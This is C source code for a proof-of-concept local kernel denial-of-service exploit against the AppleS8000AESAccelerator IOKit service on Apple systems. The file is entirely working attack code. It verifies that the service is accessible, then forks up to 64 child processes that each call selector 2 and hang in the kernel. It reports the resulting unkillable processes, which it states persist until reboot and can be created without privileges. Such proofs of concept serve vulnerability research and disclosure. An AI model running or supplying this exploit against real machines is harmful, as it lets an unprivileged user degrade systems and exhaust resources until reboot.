/*
 * aes_dos_poc.c — AES Accelerator kernel DoS PoC
 *
 * Demonstrates that calling IOConnectCallScalarMethod(sel=2) on
 * AppleS8000AESAccelerator from a forked child process creates an
 * unkillable process stuck in kernel space.
 *
 * Usage: ./aes_dos_poc [--count N] [--check-only]
 *   --count N:    Fork N child processes (default: 3)
 *   --check-only: Only check if the service opens, don't trigger hang
 *
 * Build: clang -o aes_dos_poc aes_dos_poc.c -framework IOKit -framework CoreFoundation
 */

#include <IOKit/IOKitLib.h>
#include <CoreFoundation/CoreFoundation.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <sys/wait.h>
#include <mach/mach.h>

static void child_aes_sel2(void) {
    mach_port_t masterPort;
    IOMainPort(kIOMainPortDefault, &masterPort);

    CFMutableDictionaryRef matchDict = IOServiceMatching("AppleS8000AESAccelerator");
    io_iterator_t iter;
    kern_return_t kr = IOServiceGetMatchingServices(masterPort, matchDict, &iter);
    if (kr != KERN_SUCCESS) _exit(2);

    io_service_t service = IOIteratorNext(iter);
    if (service == IO_OBJECT_NULL) { IOObjectRelease(iter); _exit(2); }

    io_connect_t conn = IO_OBJECT_NULL;
    kr = IOServiceOpen(service, mach_task_self(), 0, &conn);
    IOObjectRelease(service);
    IOObjectRelease(iter);

    if (kr != KERN_SUCCESS || conn == IO_OBJECT_NULL) _exit(3);

    /* This call is expected to hang in kernel space */
    uint64_t output[4] = {0};
    uint32_t outputCnt = 4;
    kr = IOConnectCallScalarMethod(conn, 2, NULL, 0, output, &outputCnt);

    /* If we reach here, the hang didn't occur */
    IOServiceClose(conn);
    _exit(0);
}

int main(int argc, char **argv) {
    int count = 3;
    int check_only = 0;

    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--count") == 0 && i + 1 < argc)
            count = atoi(argv[++i]);
        else if (strcmp(argv[i], "--check-only") == 0)
            check_only = 1;
    }

    printf("=== AES Accelerator Kernel DoS PoC ===\n");
    printf("UID: %d, EUID: %d\n", getuid(), geteuid());
    printf("Mode: %s\n", check_only ? "CHECK ONLY" : "REPRODUCE");
    if (!check_only) printf("Fork count: %d\n", count);
    printf("\n");

    /* Step 1: Verify service is accessible */
    printf("[1] Checking AppleS8000AESAccelerator accessibility...\n");
    mach_port_t masterPort;
    IOMainPort(kIOMainPortDefault, &masterPort);

    CFMutableDictionaryRef matchDict = IOServiceMatching("AppleS8000AESAccelerator");
    io_iterator_t iter;
    kern_return_t kr = IOServiceGetMatchingServices(masterPort, matchDict, &iter);
    if (kr != KERN_SUCCESS) {
        printf("[FAIL] Cannot find AES service: 0x%08x\n", kr);
        return 1;
    }

    io_service_t service = IOIteratorNext(iter);
    if (service == IO_OBJECT_NULL) {
        printf("[FAIL] No AES service instances\n");
        IOObjectRelease(iter);
        return 1;
    }

    io_connect_t conn = IO_OBJECT_NULL;
    kr = IOServiceOpen(service, mach_task_self(), 0, &conn);
    if (kr != KERN_SUCCESS) {
        printf("[FAIL] Cannot open AES service: 0x%08x\n", kr);
        IOObjectRelease(service);
        IOObjectRelease(iter);
        return 1;
    }
    printf("    Service opened successfully (type=0)\n");

    /* Step 2: Test selector 2 in parent process (should succeed) */
    printf("[2] Testing selector 2 in parent process...\n");
    uint64_t output[4] = {0};
    uint32_t outputCnt = 4;
    kr = IOConnectCallScalarMethod(conn, 2, NULL, 0, output, &outputCnt);
    printf("    Result: 0x%08x (%s)\n", kr,
        kr == KERN_SUCCESS ? "SUCCESS" : "FAILED");

    IOServiceClose(conn);
    IOObjectRelease(service);
    IOObjectRelease(iter);

    if (check_only) {
        printf("\n[CHECK ONLY] Service is accessible, selector 2 %s\n",
            kr == KERN_SUCCESS ? "succeeds" : "fails");
        return 0;
    }

    /* Step 3: Fork children that will hang */
    printf("[3] Forking %d child processes to trigger kernel hang...\n", count);
    printf("    Each child will call AES sel 2 — expected to hang in kernel\n");
    printf("    Waiting 15 seconds per child for hang detection...\n\n");

    pid_t children[64];
    int hung_count = 0;
    int unkillable_count = 0;

    for (int i = 0; i < count && i < 64; i++) {
        fflush(stdout);
        pid_t pid = fork();
        if (pid < 0) {
            perror("fork");
            continue;
        }
        if (pid == 0) {
            child_aes_sel2();
            _exit(99); /* unreachable */
        }

        children[i] = pid;
        printf("    Child %d: PID %d spawned\n", i + 1, pid);

        /* Wait 15 seconds for the child */
        int status;
        int completed = 0;
        for (int t = 0; t < 15; t++) {
            pid_t w = waitpid(pid, &status, WNOHANG);
            if (w > 0) {
                if (WIFEXITED(status)) {
                    printf("    Child %d: exited with code %d (NOT hung)\n",
                        i + 1, WEXITSTATUS(status));
                } else if (WIFSIGNALED(status)) {
                    printf("    Child %d: killed by signal %d\n",
                        i + 1, WTERMSIG(status));
                }
                completed = 1;
                break;
            }
            sleep(1);
        }

        if (!completed) {
            hung_count++;
            printf("    Child %d: HUNG after 15s — attempting SIGKILL...\n", i + 1);
            kill(pid, SIGKILL);
            sleep(2);

            pid_t w = waitpid(pid, &status, WNOHANG);
            if (w == 0) {
                unkillable_count++;
                printf("    Child %d: UNKILLABLE — stuck in uninterruptible kernel state\n", i + 1);
            } else {
                printf("    Child %d: killed successfully (was hung but killable)\n", i + 1);
            }
        }
    }

    /* Step 4: Summary */
    printf("\n=== RESULTS ===\n");
    printf("Children forked: %d\n", count);
    printf("Hung processes:  %d\n", hung_count);
    printf("Unkillable:      %d\n", unkillable_count);

    if (unkillable_count > 0) {
        printf("\n[CONFIRMED] AES Accelerator kernel DoS is REPRODUCIBLE\n");
        printf("  - %d unkillable zombie process(es) created from unprivileged\n", unkillable_count);
        printf("  - These processes will persist until reboot\n");
        printf("  - Each holds a Mach port to the AES engine\n");

        /* Check if we can still use AES after creating zombies */
        printf("\n[4] Testing if AES is still usable after creating zombies...\n");
        matchDict = IOServiceMatching("AppleS8000AESAccelerator");
        kr = IOServiceGetMatchingServices(masterPort, matchDict, &iter);
        if (kr == KERN_SUCCESS) {
            service = IOIteratorNext(iter);
            if (service != IO_OBJECT_NULL) {
                kr = IOServiceOpen(service, mach_task_self(), 0, &conn);
                if (kr == KERN_SUCCESS) {
                    outputCnt = 4;
                    kr = IOConnectCallScalarMethod(conn, 2, NULL, 0, output, &outputCnt);
                    printf("    AES sel 2 in parent after zombies: 0x%08x (%s)\n",
                        kr, kr == KERN_SUCCESS ? "STILL WORKS" : "BROKEN");
                    IOServiceClose(conn);
                } else {
                    printf("    Cannot reopen AES after zombies: 0x%08x\n", kr);
                }
                IOObjectRelease(service);
            }
            IOObjectRelease(iter);
        }
    } else if (hung_count > 0) {
        printf("\n[PARTIAL] Processes hung but were killable — not a full DoS\n");
    } else {
        printf("\n[NOT REPRODUCED] No hangs observed in this run\n");
    }

    return 0;
}
